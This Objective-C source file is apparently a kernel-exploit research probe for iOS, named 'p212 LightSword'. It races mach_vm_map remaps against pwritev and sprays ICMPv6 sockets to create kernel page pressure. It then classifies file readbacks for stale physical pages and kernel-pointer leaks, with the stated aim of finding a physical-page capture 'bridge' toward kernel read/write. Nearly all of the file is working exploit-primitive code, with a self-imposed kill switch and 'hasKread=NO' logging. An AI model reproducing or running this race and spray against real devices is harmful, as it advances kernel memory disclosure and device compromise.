//
//  P212LsWindow.m — p212: LightSword WRONG ground-truth + choreography audit.
//
//  Clean-room probe (no GPL/foreign code). Built to answer one question with
//  zero choreography ambiguity: when a LightSword pwritev file readback is a
//  uniform searchObj tag PAGE_ID(k) with k != expected, did the kernel copy
//  bytes from a page that is NOT mapped at the source VA (a real stale-page /
//  physical-capture window), or did our own mapping choreography put page k
//  there (userspace race artifact)?
//
//  Differences from LSIDCalib.m:
//   - C11 stdatomic seq_cst handshake (cs2 pattern), never plain volatile.
//   - One persistent swap thread; synchronous pwritev on main thread (cs2
//     pattern). No per-call pthread_create, no shared static worker args.
//   - Non-kernel-band random fill hmarker (top 16 bits 0x2D4B). NO heap
//     anchors, NO p159/p063 calls inside the tap, NO lockSurf/mlock pinning
//     of searchMap. Fill can never masquerade as a kernel pointer or PAGE_ID.
//   - CPU ground truth: main reads *(pcBig+0x4000) directly before remapping
//     pcBig back, and compares it with what pwritev wrote to the file.
//   - Strict taxonomy:
//       C_M0          = all fill hmarker
//       C_CORRECT     = all PAGE_ID(expected)
//       C_WRONG       = all PAGE_ID(k), k != expected, k < npages, split into:
//           sub_mo_diff : swap thread's last mach_vm_map used offset != off
//           sub_va_k    : last_map_off == off AND cpu_after == PAGE_ID(k)
//                         (VA really points to page k — mapping offset result)
//           sub_div     : last_map_off == off AND cpu_after != PAGE_ID(k)
//                         (pwritev delivered page k, CPU at VA sees other page)
//       C_ZERO        = all zero
//       C_PARTIAL_OWN = mixed qwords, every qword is hmarker / 0 / valid PAGE_ID
//       C_FOREIGN     = >=1 qword that is neither hmarker, 0, nor valid PAGE_ID
//                       (count kernel-band qwords among these separately)
//       C_SHORT       = w != 0x4000 or pread short (never counted as hit)
//
//  Honesty: hasKread stays NO. Kill switch Documents/p212_noarm.txt checked
//  BEFORE opening/truncating log; static per-process one-tap latch checked
//  before log open too. Log: Documents/p212_ls_window_log.txt.
//

#import "P212LsWindow.h"

#include <errno.h>
#include <fcntl.h>
#include <mach/mach.h>
#include <mach/mach_time.h>
#include <pthread.h>
#include <stdarg.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <netinet/icmp6.h>
#include <sys/sysctl.h>
#include <sys/uio.h>
#include <unistd.h>

#ifndef F_NOCACHE
#define F_NOCACHE 48
#endif

#define P212_PS         0x4000ULL
#define P212_WIN        0x8000ULL
#define P212_NPAGES     0x2000U   /* 8192 pages = 128 MiB, identical to LSIDCalib searchMap */
#define P212_SEARCH_SZ  ((uint64_t)P212_NPAGES * P212_PS)
#define P212_TAG_BASE   0xC0DEC0DE00000000ULL
#define P212_ID(i)      (P212_TAG_BASE | (uint64_t)(i))
#define P212_RQ         512   /* 4096 B = 512 qwords */
#define P212_SPRING     512   /* max held churn sockets */
#define P212_M0_Q1_OFF  0x4008ULL

kern_return_t mach_vm_map(vm_map_t target_task, mach_vm_address_t *address,
                          mach_vm_size_t size, mach_vm_offset_t mask, int flags,
                          mem_entry_name_port_t object, memory_object_offset_t offset,
                          boolean_t copy, vm_prot_t cur_protection,
                          vm_prot_t max_protection, vm_inherit_t inheritance);
kern_return_t mach_vm_allocate(vm_map_t target, mach_vm_address_t *address,
                               mach_vm_size_t size, int flags);
kern_return_t mach_vm_deallocate(vm_map_t target, mach_vm_address_t address,
                                 mach_vm_size_t size);

static int p212_log_fd = -1;
static _Atomic int p212_go = 0;
static _Atomic int p212_race_sync = 0;
static _Atomic uint64_t p212_map_off_req = 0;
static _Atomic uint64_t p212_last_map_off = 0;
static _Atomic int p212_last_map_kr = 0;
static _Atomic int p212_spray_go = 0;

static mach_vm_address_t p212_pcBig = 0;
static mach_port_t p212_searchObj = MACH_PORT_NULL;
static mach_port_t p212_m0Obj = MACH_PORT_NULL;
static int p212_swap_stalled = 0;

static double p212_now_ms(void) {
    static mach_timebase_info_data_t tb;
    static dispatch_once_t onceTok;
    dispatch_once(&onceTok, ^{ mach_timebase_info(&tb); });
    uint64_t t = mach_absolute_time();
    return (double)t * (double)tb.numer / (double)tb.denom / 1000000.0;
}

static void p212_log(const char *fmt, ...) __attribute__((format(printf, 1, 2)));
static void p212_log(const char *fmt, ...) {
    if (p212_log_fd < 0) return;
    char buf[1536];
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (n <= 0) return;
    if (n >= (int)sizeof(buf)) n = (int)sizeof(buf) - 1;
    buf[n++] = '\n';
    ssize_t wr = write(p212_log_fd, buf, (size_t)n);
    (void)wr;
}

static void p212_flush(void) {
    if (p212_log_fd >= 0) fcntl(p212_log_fd, F_FULLFSYNC);
}

static void *p212_swap_thread(void *arg) {
    (void)arg;
    pthread_set_qos_class_self_np(QOS_CLASS_USER_INITIATED, 0);
    while (atomic_load_explicit(&p212_go, memory_order_seq_cst) != 0) {
        while (atomic_load_explicit(&p212_race_sync, memory_order_seq_cst) == 0) {
            if (atomic_load_explicit(&p212_go, memory_order_seq_cst) == 0) return NULL;
        }
        if (atomic_load_explicit(&p212_go, memory_order_seq_cst) == 0) return NULL;
        uint64_t off = atomic_load_explicit(&p212_map_off_req, memory_order_seq_cst);
        mach_vm_address_t a = p212_pcBig;
        kern_return_t kr = mach_vm_map(mach_task_self(), &a, P212_WIN, 0,
                                       VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE,
                                       p212_searchObj, off, false,
                                       VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);
        atomic_store_explicit(&p212_last_map_off, off, memory_order_seq_cst);
        atomic_store_explicit(&p212_last_map_kr, (int)kr, memory_order_seq_cst);
        atomic_store_explicit(&p212_race_sync, 0, memory_order_seq_cst);
    }
    return NULL;
}

static int p212_ring_fds[P212_SPRING];
static int p212_ring_pos = 0;
static int p212_ring_fill = 0;

static void *p212_spray_thread(void *arg) {
    (void)arg;
    pthread_set_qos_class_self_np(QOS_CLASS_UTILITY, 0);
    while (atomic_load_explicit(&p212_spray_go, memory_order_seq_cst) != 0) {
        for (int i = 0; i < 32; i++) {
            int fd = socket(AF_INET6, SOCK_DGRAM, IPPROTO_ICMPV6);
            if (fd < 0) {
                usleep(20000);
                break;
            }
            if (p212_ring_fill < P212_SPRING) {
                p212_ring_fds[p212_ring_fill++] = fd;
            } else {
                close(p212_ring_fds[p212_ring_pos]);
                p212_ring_fds[p212_ring_pos] = fd;
                p212_ring_pos = (p212_ring_pos + 1) % P212_SPRING;
            }
        }
        usleep(3000);
    }
    return NULL;
}

typedef enum {
    P212_C_M0 = 0, P212_C_CORRECT, P212_C_WRONG, P212_C_ZERO,
    P212_C_PARTIAL_OWN, P212_C_FOREIGN, P212_C_SHORT
} p212_cls_t;

typedef struct {
    uint64_t m0, correct, wrong, zero, pown, foreign, cshort;
    uint64_t w_short, map_kr_err;
    uint64_t sub_mo_diff, sub_va_k, sub_div;
    uint64_t correct_cpu_mismatch;
    uint64_t foreign_kptr_qwords, foreign_nonkptr_qwords;
    int wrong_details_logged;
    int foreign_details_logged;
} p212_stats_t;

static uint64_t p212_np_pages(void) { return (uint64_t)P212_NPAGES; }

/* Full classifier that knows hmarker so C_PARTIAL_OWN and C_FOREIGN are exact. */
static p212_cls_t p212_classify_full(const uint8_t *rb, uint64_t hmarker,
                                     uint32_t expected, uint64_t *got_idx_out,
                                     int *kptr_out, int *nonk_out) {
    const uint64_t *q = (const uint64_t *)rb;
    uint64_t first = q[0];
    int all = 1;
    for (int i = 1; i < P212_RQ; i++) if (q[i] != first) { all = 0; break; }
    *got_idx_out = 0;
    *kptr_out = 0;
    *nonk_out = 0;
    if (all) {
        if (first == hmarker) return P212_C_M0;
        if (first == 0) return P212_C_ZERO;
        if ((first & 0xFFFFFFFF00000000ULL) == P212_TAG_BASE) {
            uint64_t idx = (uint64_t)(uint32_t)(first & 0xFFFFFFFFULL);
            if (idx < p212_np_pages()) {
                *got_idx_out = idx;
                return (idx == expected) ? P212_C_CORRECT : P212_C_WRONG;
            }
        }
    }
    /* Non-uniform or non-standard single value: scan every qword for content
       that is NOT our own hmarker and NOT a valid PAGE_ID(i). Zeros mixed
       into non-uniform pages are holes, not foreign content. */
    for (int i = 0; i < P212_RQ; i++) {
        uint64_t v = q[i];
        if (v == hmarker || v == 0) continue;
        if ((v & 0xFFFFFFFF00000000ULL) == P212_TAG_BASE &&
            (uint64_t)(uint32_t)(v & 0xFFFFFFFFULL) < p212_np_pages()) {
            continue;
        }
        if ((v >> 36) == 0xfffffff0ULL || (v >> 32) == 0xfffffe00ULL ||
            (v >> 48) == 0xffffULL) {
            (*kptr_out)++;
        } else {
            (*nonk_out)++;
        }
    }
    if (*kptr_out > 0 || *nonk_out > 0) return P212_C_FOREIGN;
    return P212_C_PARTIAL_OWN;
}

/* Run one iteration. do_swap=1 races swap thread; do_swap=0 maps searchObj
   at off directly on main BEFORE pwritev (deterministic control) or leaves
   M0 mapped (use_direct_map=0). */
static void p212_iter(int fdMark, const uint8_t *zbuf, uint64_t hmarker,
                      uint64_t off, int use_swap, int map_direct,
                      p212_stats_t *st) {
    mach_vm_address_t a = p212_pcBig;
    kern_return_t kr0 = mach_vm_map(mach_task_self(), &a, P212_WIN, 0,
                                    VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE,
                                    p212_m0Obj, 0, false,
                                    VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);
    if (kr0 != KERN_SUCCESS) { st->map_kr_err++; return; }
    memset_pattern8((void *)p212_pcBig, &hmarker, P212_WIN);

    ssize_t wz = pwrite(fdMark, zbuf, 0x1000, 0x3f00);
    if (wz != 0x1000) { st->map_kr_err++; }

    uint32_t pg = (uint32_t)(off / P212_PS);
    uint32_t expected = pg + 1;
    struct iovec iov = { (void *)(p212_pcBig + 0x3f00), (size_t)P212_PS };

    ssize_t w = 0;
    int e = 0;
    if (use_swap) {
        atomic_store_explicit(&p212_map_off_req, off, memory_order_seq_cst);
        atomic_store_explicit(&p212_last_map_kr, 0, memory_order_seq_cst);
        atomic_store_explicit(&p212_race_sync, 1, memory_order_seq_cst);
        errno = 0;
        w = pwritev(fdMark, &iov, 1, 0x3f00);
        e = (w < 0) ? errno : 0;
        double t0 = p212_now_ms();
        while (atomic_load_explicit(&p212_race_sync, memory_order_seq_cst) != 0) {
            if (p212_now_ms() - t0 > 5000.0) {
                p212_swap_stalled = 1;
                p212_log("[STALL] swap race_sync stuck >5s at off=0x%llx — aborting run cleanly", off);
                atomic_store_explicit(&p212_go, 0, memory_order_seq_cst);
                return;
            }
        }
    } else if (map_direct) {
        mach_vm_address_t ad = p212_pcBig;
        kern_return_t krd = mach_vm_map(mach_task_self(), &ad, P212_WIN, 0,
                                        VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE,
                                        p212_searchObj, off, false,
                                        VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);
        if (krd != KERN_SUCCESS) st->map_kr_err++;
        errno = 0;
        w = pwritev(fdMark, &iov, 1, 0x3f00);
        e = (w < 0) ? errno : 0;
    } else {
        errno = 0;
        w = pwritev(fdMark, &iov, 1, 0x3f00);
        e = (w < 0) ? errno : 0;
    }

    uint64_t cpu_after = *(volatile uint64_t *)(p212_pcBig + P212_PS);
    uint64_t cpu_after_q1 = *(volatile uint64_t *)(p212_pcBig + P212_M0_Q1_OFF);
    uint64_t last_off = atomic_load_explicit(&p212_last_map_off, memory_order_seq_cst);
    int last_kr = atomic_load_explicit(&p212_last_map_kr, memory_order_seq_cst);
    if (last_kr != 0) st->map_kr_err++;

    /* Restore M0 mapping before pread / next iteration (after cpu_after read). */
    mach_vm_address_t ar = p212_pcBig;
    mach_vm_map(mach_task_self(), &ar, P212_WIN, 0,
                VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE,
                p212_m0Obj, 0, false,
                VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);

    uint8_t rb[4096];
    memset(rb, 0xA5, sizeof(rb));
    ssize_t nr = pread(fdMark, rb, sizeof(rb), 0x4000);
    if (w != (ssize_t)P212_PS || nr != (ssize_t)sizeof(rb)) {
        st->cshort++;
        st->w_short++;
        if (st->cshort <= 8)
            p212_log("  SHORT/ERR off=0x%llx w=%zd e=%d nr=%zd", off, w, e, nr);
        return;
    }

    uint64_t got_idx = 0;
    int kptr_n = 0, nonk_n = 0;
    p212_cls_t c = p212_classify_full(rb, hmarker, expected, &got_idx, &kptr_n, &nonk_n);
    switch (c) {
        case P212_C_M0: st->m0++; break;
        case P212_C_ZERO: st->zero++; break;
        case P212_C_CORRECT:
            st->correct++;
            if (cpu_after != P212_ID(expected)) {
                st->correct_cpu_mismatch++;
                if (st->correct_cpu_mismatch <= 8)
                    p212_log("  CORRECT-CPU-MISMATCH off=0x%llx exp=%u cpu_after=0x%016llx",
                             off, expected, cpu_after);
            }
            break;
        case P212_C_PARTIAL_OWN: st->pown++; break;
        case P212_C_WRONG: {
            st->wrong++;
            const char *sub = "UNKNOWN";
            if (last_off != off) {
                st->sub_mo_diff++;
                sub = "MO_DIFF";
            } else if (cpu_after == P212_ID(got_idx)) {
                st->sub_va_k++;
                sub = "VA_TAG_K";
            } else {
                st->sub_div++;
                sub = "DIVERGENT";
            }
            if (st->wrong_details_logged < 16) {
                st->wrong_details_logged++;
                p212_log("  WRONG[%s] off=0x%llx exp=%u k=%llu delta=%lld cpu_q0=0x%016llx cpu_q1=0x%016llx last_off=0x%llx",
                         sub, off, expected, (unsigned long long)got_idx,
                         (long long)((int64_t)got_idx - (int64_t)expected),
                         cpu_after, cpu_after_q1, last_off);
            }
            break;
        }
        case P212_C_FOREIGN:
            st->foreign++;
            st->foreign_kptr_qwords += (uint64_t)kptr_n;
            st->foreign_nonkptr_qwords += (uint64_t)nonk_n;
            if (st->foreign_details_logged < 16) {
                st->foreign_details_logged++;
                p212_log("  FOREIGN off=0x%llx kptr_q=%d nonk_q=%d q0=0x%016llx q1=0x%016llx cpu_q0=0x%016llx",
                         off, kptr_n, nonk_n,
                         ((const uint64_t *)rb)[0], ((const uint64_t *)rb)[1], cpu_after);
            }
            break;
        case P212_C_SHORT: st->cshort++; break;
    }
}

static void p212_stats_line(const char *tag, const p212_stats_t *s) {
    p212_log("%s: M0=%llu CORRECT=%llu WRONG=%llu [MO_DIFF=%llu VA_K=%llu DIVERGENT=%llu] ZERO=%llu PARTIAL_OWN=%llu FOREIGN=%llu (kptr_q=%llu nonk_q=%llu) SHORT=%llu mapErr=%llu corrCpuMis=%llu",
             tag,
             (unsigned long long)s->m0, (unsigned long long)s->correct,
             (unsigned long long)s->wrong,
             (unsigned long long)s->sub_mo_diff, (unsigned long long)s->sub_va_k,
             (unsigned long long)s->sub_div,
             (unsigned long long)s->zero, (unsigned long long)s->pown,
             (unsigned long long)s->foreign,
             (unsigned long long)s->foreign_kptr_qwords,
             (unsigned long long)s->foreign_nonkptr_qwords,
             (unsigned long long)s->cshort, (unsigned long long)s->map_kr_err,
             (unsigned long long)s->correct_cpu_mismatch);
}

static int p212_load_offsets_from_file(const char *path, uint64_t *dst, int cap, int nSoFar) {
    FILE *f = fopen(path, "r");
    if (!f) return nSoFar;
    char line[64];
    while (nSoFar < cap && fgets(line, sizeof(line), f)) {
        char *s = line;
        while (*s == ' ' || *s == '\t') s++;
        if (s[0] != '0' || s[1] != 'x') continue;
        uint64_t v = strtoull(s, NULL, 16);
        if (v == 0 || v % (uint64_t)P212_PS != 0) continue;
        uint64_t pg = v / P212_PS;
        if (pg + 2 >= p212_np_pages()) continue;
        int dup = 0;
        for (int i = 0; i < nSoFar; i++) if (dst[i] == v) { dup = 1; break; }
        if (!dup) dst[nSoFar++] = v;
    }
    fclose(f);
    return nSoFar;
}

@implementation P212LsWindow

+ (NSString *)tap {
    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    NSString *nsPath = [docs stringByAppendingPathComponent:@"p212_noarm.txt"];
    if ([NSFileManager.defaultManager fileExistsAtPath:nsPath]) {
        return @"p212 KILLED by Documents/p212_noarm.txt (before log open). hasKread=NO";
    }
    static int s_p212_once = 0;
    if (s_p212_once) {
        return @"p212 already ran in this process — force-quit app before re-running (log NOT wiped). hasKread=NO";
    }
    s_p212_once = 1;

    NSString *lp = [docs stringByAppendingPathComponent:@"p212_ls_window_log.txt"];
    p212_log_fd = open([lp fileSystemRepresentation], O_CREAT | O_TRUNC | O_WRONLY, 0644);
    if (p212_log_fd < 0) {
        return [NSString stringWithFormat:@"p212 log open failed errno=%d", errno];
    }
    p212_log("=== P212 LightSword WRONG ground-truth audit (seq_cst + CPU ground truth, no anchors) ===");
    char machn[64] = "?", osv[32] = "?", buuid[64] = "?";
    size_t l1 = sizeof(machn), l2 = sizeof(osv), l3 = sizeof(buuid);
    sysctlbyname("hw.machine", machn, &l1, NULL, 0);
    sysctlbyname("kern.osversion", osv, &l2, NULL, 0);
    sysctlbyname("kern.bootuuid", buuid, &l3, NULL, 0);
    p212_log("IDENT device=%s os=%s bootuuid=%s", machn, osv, buuid);
    p212_log("HONESTY: hasKread=NO. This probe measures mapping-vs-copy divergence; it is not KRW.");
    p212_flush();

    NSString *scratch = [docs stringByAppendingPathComponent:@"p212_scratch.bin"];
    int fdMark = open([scratch fileSystemRepresentation], O_CREAT | O_RDWR | O_TRUNC, 0644);
    if (fdMark < 0) {
        p212_log("scratch open failed errno=%d", errno);
        close(p212_log_fd); p212_log_fd = -1;
        return @"p212 scratch file open failed (see log)";
    }
    ftruncate(fdMark, 0x20000);
    fcntl(fdMark, F_NOCACHE, 1);

    uint64_t hmarker = ((((uint64_t)arc4random() << 32) | arc4random()) & 0x0000FFFFFFFFFFFFULL) | 0x2D4B000000000000ULL;
    p212_log("fill hmarker=0x%016llx (non-pointer, non-PAGE_ID)", hmarker);

    mach_vm_address_t searchMap = 0;
    kern_return_t kr = mach_vm_allocate(mach_task_self(), &searchMap, P212_SEARCH_SZ, VM_FLAGS_ANYWHERE);
    if (kr != KERN_SUCCESS) {
        p212_log("searchMap alloc failed kr=0x%x", kr);
        close(fdMark); unlink([scratch fileSystemRepresentation]);
        close(p212_log_fd); p212_log_fd = -1;
        return @"p212 searchMap alloc failed";
    }
    uint64_t idarr[P212_PS / 8];
    for (uint32_t i = 0; i < P212_NPAGES; i++) {
        uint64_t tag = P212_ID(i);
        for (size_t q = 0; q < P212_PS / 8; q++) idarr[q] = tag;
        memcpy((void *)(searchMap + (uint64_t)i * P212_PS), idarr, P212_PS);
    }
    mach_vm_size_t esz = P212_SEARCH_SZ;
    p212_searchObj = MACH_PORT_NULL;
    kr = mach_make_memory_entry_64(mach_task_self(), &esz, searchMap, VM_PROT_DEFAULT, &p212_searchObj, 0);
    if (kr != KERN_SUCCESS || p212_searchObj == MACH_PORT_NULL) {
        p212_log("searchObj entry failed kr=0x%x", kr);
        mach_vm_deallocate(mach_task_self(), searchMap, P212_SEARCH_SZ);
        close(fdMark); unlink([scratch fileSystemRepresentation]);
        close(p212_log_fd); p212_log_fd = -1;
        return @"p212 searchObj memory entry failed";
    }

    mach_vm_address_t m0Buf = 0;
    mach_vm_allocate(mach_task_self(), &m0Buf, P212_WIN, VM_FLAGS_ANYWHERE);
    p212_m0Obj = MACH_PORT_NULL;
    mach_vm_size_t msz = P212_WIN;
    kr = mach_make_memory_entry_64(mach_task_self(), &msz, m0Buf, VM_PROT_DEFAULT, &p212_m0Obj, 0);
    mach_vm_address_t pcBigMap = 0;
    if (kr == KERN_SUCCESS && p212_m0Obj != MACH_PORT_NULL) {
        kr = mach_vm_map(mach_task_self(), &pcBigMap, P212_WIN, 0, VM_FLAGS_ANYWHERE,
                         p212_m0Obj, 0, false, VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);
    } else {
        kr = KERN_FAILURE;
    }
    if (kr != KERN_SUCCESS) {
        p212_log("pcBig map failed kr=0x%x", kr);
        mach_port_deallocate(mach_task_self(), p212_searchObj);
        mach_vm_deallocate(mach_task_self(), m0Buf, P212_WIN);
        mach_vm_deallocate(mach_task_self(), searchMap, P212_SEARCH_SZ);
        close(fdMark); unlink([scratch fileSystemRepresentation]);
        close(p212_log_fd); p212_log_fd = -1;
        return @"p212 pcBig mapping failed";
    }
    p212_pcBig = pcBigMap;
    memset_pattern8((void *)p212_pcBig, &hmarker, P212_WIN);

    /* Gentle socket churn for kernel-side page pressure (no 2M socket storm). */
    atomic_store_explicit(&p212_spray_go, 1, memory_order_seq_cst);
    pthread_t thSpray = 0;
    int sprayOk = (pthread_create(&thSpray, NULL, p212_spray_thread, NULL) == 0);

    /* Swap thread. */
    atomic_store_explicit(&p212_go, 1, memory_order_seq_cst);
    atomic_store_explicit(&p212_race_sync, 0, memory_order_seq_cst);
    pthread_t thSwap = 0;
    int swapOk = (pthread_create(&thSwap, NULL, p212_swap_thread, NULL) == 0);
    if (!swapOk) atomic_store_explicit(&p212_go, 0, memory_order_seq_cst);

    uint8_t *zbuf = calloc(1, 0x1000);
    p212_stats_t sA0 = {0}, sA1 = {0}, sA2 = {0}, sA3 = {0};

    /* A0: no-remap control (M0 only) — must be 100% C_M0. */
    for (int i = 0; i < 100; i++) {
        p212_iter(fdMark, zbuf, hmarker, 0, 0, 0, &sA0);
        if (p212_swap_stalled) break;
    }
    p212_stats_line("A0 no-remap control (n=100)", &sA0);
    p212_flush();

    /* A1: deterministic direct map at off BEFORE pwritev (no race) — must be 100% C_CORRECT. */
    for (int i = 0; i < 200 && !p212_swap_stalled; i++) {
        uint64_t off = ((uint64_t)(i * 19) % (P212_NPAGES - 2)) * P212_PS;
        p212_iter(fdMark, zbuf, hmarker, off, 0, 1, &sA1);
    }
    p212_stats_line("A1 deterministic map control (n=200)", &sA1);
    p212_flush();

    /* A2: raced sweep (stride 4 pages) x 12 tries. */
    if (swapOk && !p212_swap_stalled) {
        double tStart = p212_now_ms();
        uint32_t doneOffs = 0;
        for (uint32_t start = 0; start + 2 < P212_NPAGES && !p212_swap_stalled; start += 4) {
            uint64_t off = (uint64_t)start * P212_PS;
            for (int it = 0; it < 12; it++) {
                p212_iter(fdMark, zbuf, hmarker, off, 1, 0, &sA2);
                if (p212_swap_stalled) break;
            }
            doneOffs++;
            if ((doneOffs & 0x3F) == 0) {
                p212_flush();
                if (p212_now_ms() - tStart > 90000.0) {
                    p212_log("A2 time budget reached after %u offsets — moving to A3", doneOffs);
                    break;
                }
            }
        }
        p212_log("A2 completed offsets=%u", doneOffs);
        p212_stats_line("A2 raced sweep", &sA2);
        p212_flush();
    } else {
        p212_log("A2 SKIPPED (swapOk=%d stalled=%d)", swapOk, p212_swap_stalled);
    }

    /* A3: replay persisted WRONG offsets first, then persisted hot offsets. */
    if (swapOk && !p212_swap_stalled) {
        uint64_t cand[64];
        int nc = 0;
        nc = p212_load_offsets_from_file([[docs stringByAppendingPathComponent:@"lightsword_wrong.txt"] fileSystemRepresentation], cand, 64, nc);
        int nWrongSeeds = nc;
        nc = p212_load_offsets_from_file([[docs stringByAppendingPathComponent:@"lightsword_hot.txt"] fileSystemRepresentation], cand, 64, nc);
        p212_log("A3 persisted WRONG seeds=%d, total candidates (cap 64)=%d", nWrongSeeds, nc);
        double tStart3 = p212_now_ms();
        for (int ci = 0; ci < nc && !p212_swap_stalled; ci++) {
            uint64_t off = cand[ci];
            uint64_t w0 = sA3.wrong, f0 = sA3.foreign, d0 = sA3.sub_div, vk0 = sA3.sub_va_k, m0c = sA3.sub_mo_diff;
            for (int it = 0; it < 80; it++) {
                p212_iter(fdMark, zbuf, hmarker, off, 1, 0, &sA3);
                if (p212_swap_stalled) break;
            }
            if (sA3.wrong > w0 || sA3.foreign > f0) {
                p212_log("  A3 candidate off=0x%llx: wrong=%llu (div=%llu va_k=%llu mo=%llu) foreign=%llu",
                         off, (unsigned long long)(sA3.wrong - w0),
                         (unsigned long long)(sA3.sub_div - d0), (unsigned long long)(sA3.sub_va_k - vk0),
                         (unsigned long long)(sA3.sub_mo_diff - m0c), (unsigned long long)(sA3.foreign - f0));
            }
            if (p212_now_ms() - tStart3 > 60000.0) {
                p212_log("A3 time budget reached at candidate %d — stopping replay", ci);
                break;
            }
        }
        p212_stats_line("A3 persisted-offset replay", &sA3);
        p212_flush();
    }

    /* Stop threads. Never deallocate objects still referenced if a swap wedged. */
    atomic_store_explicit(&p212_spray_go, 0, memory_order_seq_cst);
    if (sprayOk) pthread_join(thSpray, NULL);
    for (int i = 0; i < p212_ring_fill; i++) close(p212_ring_fds[i]);

    atomic_store_explicit(&p212_go, 0, memory_order_seq_cst);
    atomic_store_explicit(&p212_race_sync, 0, memory_order_seq_cst);
    if (swapOk && !p212_swap_stalled) {
        pthread_join(thSwap, NULL);
        mach_vm_deallocate(mach_task_self(), p212_pcBig, P212_WIN);
        mach_port_deallocate(mach_task_self(), p212_m0Obj);
        mach_vm_deallocate(mach_task_self(), m0Buf, P212_WIN);
        mach_port_deallocate(mach_task_self(), p212_searchObj);
        mach_vm_deallocate(mach_task_self(), searchMap, P212_SEARCH_SZ);
    } else {
        if (swapOk) pthread_detach(thSwap);
        p212_log("LEAK-BY-DESIGN cleanup skipped for wedged swap thread safety (exits on force-quit)");
    }

    free(zbuf);
    close(fdMark);
    unlink([scratch fileSystemRepresentation]);

    uint64_t totWrong = sA2.wrong + sA3.wrong;
    uint64_t totDiv = sA2.sub_div + sA3.sub_div;
    uint64_t totVaK = sA2.sub_va_k + sA3.sub_va_k;
    uint64_t totMo = sA2.sub_mo_diff + sA3.sub_mo_diff;
    uint64_t totForeign = sA2.foreign + sA3.foreign;

    p212_log("=== P212 VERDICT: raced WRONG=%llu [DIVERGENT=%llu VA_K=%llu MO_DIFF=%llu] FOREIGN=%llu stalled=%d ===",
             (unsigned long long)totWrong, (unsigned long long)totDiv,
             (unsigned long long)totVaK, (unsigned long long)totMo,
             (unsigned long long)totForeign, p212_swap_stalled);
    if (totWrong == 0 && totForeign == 0) {
        p212_log("VERDICT-CLASS: NO-WRONG-UNDER-CLEAN-HANDSHAKE — legacy WRONGs not reproduced under seq_cst handshake.");
    } else if (totDiv > 0) {
        p212_log("VERDICT-CLASS: TRUE COPY-VS-MAPPING DIVERGENCE OBSERVED — investigate exact captured pages for physical reuse bridge.");
    } else if (totVaK > 0) {
        p212_log("VERDICT-CLASS: VA-LEVEL OFFSET RESULT (CPU also sees tag k at pcBig+0x4000) — mapping result differs from requested off.");
    } else if (totMo > 0) {
        p212_log("VERDICT-CLASS: HANDSHAKE MAP-OFF DIFF — inspect handshake.");
    }
    p212_log("DONE hasKread=NO");
    p212_flush();
    close(p212_log_fd); p212_log_fd = -1;

    NSString *clsStr = (totDiv > 0) ? @"DIVERGENT_COPY_HIT"
                      : (totWrong > 0 ? @"VA_OR_MOOFF_ONLY" : @"NO_WRONG_CLEAN");
    return [NSString stringWithFormat:
            @"p212 %s (%s/%s): raced WRONG=%llu [DIVERGENT=%llu VA_K=%llu MO_DIFF=%llu] FOREIGN=%llu; controls M0=%llu/100 CORRECT=%llu/200; stalled=%d. hasKread=NO. Log p212_ls_window_log.txt",
            [clsStr UTF8String], machn, osv,
            (unsigned long long)totWrong, (unsigned long long)totDiv,
            (unsigned long long)totVaK, (unsigned long long)totMo,
            (unsigned long long)totForeign,
            (unsigned long long)sA0.m0, (unsigned long long)sA1.correct,
            p212_swap_stalled];
}

@end
